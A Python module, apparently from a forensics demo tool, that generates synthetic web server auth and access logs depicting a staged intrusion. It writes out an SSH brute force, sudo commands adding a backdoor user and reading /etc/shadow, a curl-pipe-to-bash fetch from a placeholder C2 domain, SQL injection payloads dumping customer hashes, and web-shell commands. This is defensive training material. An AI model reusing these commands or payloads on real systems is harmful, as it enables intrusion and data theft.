"""Synthetic web01 auth.log and access.log."""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote

from retrace.demo.constants import (
    ATTACKER_IP,
    BACKDOOR_USER,
    BRUTE_USER,
    C2_DOMAIN,
    OPS_IP,
    SCANNER_IP,
    VICTIM_USER,
    WEB01,
    at,
)

BROWSER_UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
SQLMAP_UA = "sqlmap/1.8.11#stable (https://sqlmap.org)"
NIKTO_UA = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007241)"


def _iso(ts: datetime) -> str:
    return ts.strftime("%Y-%m-%dT%H:%M:%S.%f") + "+00:00"


def write_auth_log(path: Path, rng: random.Random) -> dict:
    lines: list[tuple[datetime, str]] = []
    pid = [2000]

    def add(ts: datetime, proc: str, msg: str, *, new_pid: bool = True) -> None:
        if new_pid:
            pid[0] += rng.randint(1, 7)
        lines.append((ts, f"{_iso(ts)} {WEB01} {proc}[{pid[0]}]: {msg}"))

    # routine admin activity across the two days
    for day, hour in [(16, 9), (16, 13), (16, 17), (17, 8), (17, 12)]:
        ts = at(hour, rng.randint(0, 50), rng.randint(0, 59), day=day)
        port = rng.randint(40000, 60000)
        add(ts, "sshd", f"Accepted publickey for opsadmin from {OPS_IP} port {port} ssh2: ED25519 SHA256:q3Vt1Y5c9")
        add(ts + timedelta(seconds=1), "sshd", "pam_unix(sshd:session): session opened for user opsadmin(uid=1000) by (uid=0)",
            new_pid=False)
        add(ts + timedelta(minutes=2), "sudo", "opsadmin : TTY=pts/0 ; PWD=/home/opsadmin ; USER=root ; "
            "COMMAND=/usr/bin/systemctl status nginx")
    # a couple of harmless typos from the admin network
    for minute in (14, 15):
        add(at(9, minute, 3, day=16), "sshd", f"Failed password for opsadmin from {OPS_IP} port 51022 ssh2")
    for h in range(0, 24, 3):
        add(at(h, 17, 1, day=16), "CRON", "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")

    # 01:10 – SSH brute force from the attacker
    users = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "git", "jenkins", BRUTE_USER]
    ts = at(1, 10, 2)
    attempts = 0
    while ts < at(1, 16, 38):
        user = rng.choice(users)
        port = rng.randint(30000, 65000)
        if user in {"root", BRUTE_USER, "ubuntu"}:
            add(ts, "sshd", f"Failed password for {user} from {ATTACKER_IP} port {port} ssh2")
        else:
            add(ts, "sshd", f"Invalid user {user} from {ATTACKER_IP} port {port}")
            add(ts + timedelta(milliseconds=400), "sshd",
                f"Failed password for invalid user {user} from {ATTACKER_IP} port {port} ssh2", new_pid=False)
        attempts += 1
        ts += timedelta(seconds=rng.uniform(1.2, 3.0))
    success = at(1, 16, 41)
    add(success, "sshd", f"Accepted password for {BRUTE_USER} from {ATTACKER_IP} port 49822 ssh2")
    add(success + timedelta(seconds=1), "sshd",
        f"pam_unix(sshd:session): session opened for user {BRUTE_USER}(uid=1001) by (uid=0)", new_pid=False)

    sudo = [
        (at(1, 18, 5), "/usr/bin/id"),
        (at(1, 18, 40), f"/usr/sbin/useradd -m -s /bin/bash {BACKDOOR_USER}"),
        (at(1, 19, 2), f"/usr/sbin/usermod -aG sudo {BACKDOOR_USER}"),
        (at(1, 19, 30), "/bin/cat /etc/shadow"),
        (at(1, 21, 12), f"/bin/sh -c curl -s http://{C2_DOMAIN}/k.sh | bash"),
    ]
    for ts, cmd in sudo:
        add(ts, "sudo", f"  {BRUTE_USER} : TTY=pts/1 ; PWD=/home/{BRUTE_USER} ; USER=root ; COMMAND={cmd}")
    add(at(1, 18, 41), "useradd", f"new user: name={BACKDOOR_USER}, UID=1002, GID=1002, home=/home/{BACKDOOR_USER}, "
        "shell=/bin/bash, from=/dev/pts/1")
    add(at(1, 19, 3), "usermod", f"add '{BACKDOOR_USER}' to group 'sudo'")
    add(at(1, 19, 3), "usermod", f"add '{BACKDOOR_USER}' to shadow group 'sudo'", new_pid=False)
    add(at(1, 19, 45), "passwd", f"pam_unix(passwd:chauthtok): password changed for {BACKDOOR_USER}")

    # 11:02 – phished credentials reused, no failures first
    reuse = at(11, 2, 13)
    add(reuse, "sshd", f"Accepted password for {VICTIM_USER} from {ATTACKER_IP} port 52114 ssh2")
    add(reuse + timedelta(seconds=1), "sshd",
        f"pam_unix(sshd:session): session opened for user {VICTIM_USER}(uid=1005) by (uid=0)", new_pid=False)

    lines.sort(key=lambda x: x[0])
    path.write_text("\n".join(line for _, line in lines) + "\n", encoding="utf-8")
    return {"brute_attempts": attempts, "brute_success": success.isoformat(), "reuse_login": reuse.isoformat()}


def _clf(ip: str, ts: datetime, method: str, target: str, status: int, size: int, ua: str, ref: str = "-") -> str:
    return (f'{ip} - - [{ts.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{method} {target} HTTP/1.1" {status} {size} '
            f'"{ref}" "{ua}"')


def write_access_log(path: Path, rng: random.Random) -> dict:
    lines: list[tuple[datetime, str]] = []
    pages = [("/", 8200), ("/index.php", 8200), ("/about", 5400), ("/contact", 4100), ("/static/app.css", 22000),
             ("/static/app.js", 61000), ("/images/logo.png", 14800), ("/login", 3900)]
    start, end = at(20, 0, day=16), at(12, 0)
    span = (end - start).total_seconds()
    clients = [f"192.0.2.{n}" for n in rng.sample(range(10, 220), 60)] + [f"10.20.{rng.randint(1, 5)}.{n}" for n in range(20, 40)]
    for _ in range(2400):
        ts = start + timedelta(seconds=rng.uniform(0, span))
        ip = rng.choice(clients)
        if rng.random() < 0.3:
            pid = rng.randint(1, 60)
            target, size = f"/products.php?id={pid}", rng.randint(5000, 5600)
        elif rng.random() < 0.1:
            target, size = f"/api/stock?sku=AC-{rng.randint(1000, 9999)}", rng.randint(300, 420)
        else:
            target, size = rng.choice(pages)
            size += rng.randint(-200, 200)
        status = 200 if rng.random() > 0.02 else 404
        lines.append((ts, _clf(ip, ts, "GET", target, status, size if status == 200 else 512, rng.choice(BROWSER_UAS))))

    # Nov 16 22:04 – opportunistic scanner: wordlist discovery + Nikto
    words = ["admin", "backup", "wp-admin", "phpmyadmin", ".git/config", ".env", "config.php.bak", "old", "test",
             "dev", "server-status", "uploads", "cgi-bin/test.cgi", "db.sql", "dump.sql", "install.php", "shell.php",
             "login.php", "administrator", "manager/html", "console", "api/v1", "debug", "logs", "tmp", "private",
             "secret", "portal", "cpanel", "webmail", "site.zip", "www.tar.gz", "robots.txt", "sitemap.xml",
             "xmlrpc.php", "readme.html", "license.txt", "web.config", "crossdomain.xml", "info.php"]
    ts = at(22, 4, 10, day=16)
    for w in words:
        status = 200 if w in {"robots.txt", "sitemap.xml", "uploads"} else 404
        lines.append((ts, _clf(SCANNER_IP, ts, "GET", f"/{w}", status, 812 if status == 200 else 512, NIKTO_UA)))
        ts += timedelta(seconds=rng.uniform(0.4, 1.1))

    # 01:31 – sqlmap against products.php from the attacker
    payloads = [
        "1'", "1\"", "1 AND 1=1", "1 AND 1=2", "1' AND '1'='1", "1' OR '1'='1", "1 ORDER BY 1--", "1 ORDER BY 5--",
        "1 ORDER BY 9--", "1 AND SLEEP(5)", "1' AND SLEEP(5)-- -", "1 UNION ALL SELECT NULL--",
        "1 UNION ALL SELECT NULL,NULL,NULL,NULL--", "-1 UNION ALL SELECT 1,@@version,3,4--",
        "-1 UNION ALL SELECT 1,schema_name,3,4 FROM information_schema.schemata--",
        "-1 UNION ALL SELECT 1,table_name,3,4 FROM information_schema.tables WHERE table_schema='shop'--",
        "-1 UNION ALL SELECT 1,column_name,3,4 FROM information_schema.columns WHERE table_name='customers'--",
        "-1 UNION ALL SELECT 1,CONCAT(email,0x3a,password_hash),3,4 FROM shop.customers--",
        "-1 UNION ALL SELECT 1,CONCAT(email,0x3a,card_last4),3,4 FROM shop.customers LIMIT 0,500--",
    ]
    ts = at(1, 31, 5)
    for i, p in enumerate(payloads * 2):
        size = 5200
        status = 200
        if "'" in p and "UNION" not in p and i % 3 == 0:
            status, size = 500, 1200
        if "FROM shop.customers" in p:
            size = rng.randint(46000, 52000)
        lines.append((ts, _clf(ATTACKER_IP, ts, "GET", f"/products.php?id={quote(p)}", status, size, SQLMAP_UA)))
        ts += timedelta(seconds=rng.uniform(8, 20))

    # 01:47 – web shell dropped through the upload form and used
    ts = at(1, 47, 2)
    lines.append((ts, _clf(ATTACKER_IP, ts, "POST", "/upload.php", 200, 220, BROWSER_UAS[1], "http://web01/upload")))
    for j, cmd in enumerate(["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /var/www/html"]):
        t = ts + timedelta(seconds=30 + j * 25)
        lines.append((t, _clf(ATTACKER_IP, t, "GET", f"/uploads/img_cache.php?cmd={quote(cmd)}", 200,
                              rng.randint(80, 2400), BROWSER_UAS[1])))

    lines.sort(key=lambda x: x[0])
    path.write_text("\n".join(line for _, line in lines) + "\n", encoding="utf-8")
    return {"requests": len(lines), "sqli_requests": len(payloads) * 2}
